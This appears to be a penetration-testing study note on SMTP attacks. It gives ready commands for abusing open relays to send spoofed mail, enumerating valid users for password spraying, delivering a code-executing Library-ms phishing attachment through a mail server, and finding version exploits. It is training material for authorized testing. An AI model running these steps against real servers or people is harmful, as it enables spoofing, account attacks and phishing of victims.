# SMTP Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Open relay | misconfigured `mynetworks` | send mail as anyone |
| 2 | User enumeration | VRFY/EXPN/RCPT TO enabled | valid usernames |
| 3 | Phishing through the server | valid creds on the relay | victim opens attachment |
| 4 | Version exploits | vulnerable server | RCE |

## 1. Open relay

The server forwards mail for any sender to any recipient.

**Manual**

```shell
nc -nv <ip> 25
```

```text
EHLO <name>
MAIL FROM:<attacker@mail.com>
RCPT TO:<user@target.com>
DATA
Subject: relay-test

pwn
.
QUIT
```

**Automatic**

```shell
swaks --server <ip> --from <attacker@mail.com> --to <user@target.com> --header "Subject: test" --body "Relay-test"
```

> Verify first with `nmap <ip> -p 25 --script smtp-open-relay -v`.

## 2. User enumeration

```shell
smtp-user-enum -M VRFY -u <user> -t <ip>
smtp-user-enum -M RCPT -U <user.list> -t <ip>
nmap <ip> -p 25 --script smtp-enum-users
```

> Valid users feed password spraying against SSH, WinRM, RDP and web logins.

## 3. Phishing through the server

Use the mail server as the delivery channel: send an attachment that executes code when opened.

```shell
swaks -t <victim@domain> --from <sender@domain> --attach @config.Library-ms --server <ip> --body @body.txt --header "Subject: Staging Script" --suppress-data -ap
```

> Full chain (WebDAV, `.lnk`, PowerCat): [[OSCP/TTP/🧩 Pre-exploitation/Client-side Attacks/Abusing Windows Library Files|Abusing Windows Library Files]] · [[OSCP/Assembling the Pieces/Beyond/Phishing|Phishing]].

## 4. Version exploits

```shell
searchsploit sendmail <version>
searchsploit exim <version>
searchsploit hmailserver <version>
```

> Example: Sendmail + `clamav-milter` < 0.91.2 → CVE-2007-4560 (see ClamAV in the main note).

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/25,465,587 SMTP/SMTP|SMTP]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
- [[OSCP/TTP/🧩 Pre-exploitation/Client-side Attacks/Abusing Windows Library Files|Abusing Windows Library Files]]
- [[OSCP/Assembling the Pieces/Beyond/Phishing|Phishing]]
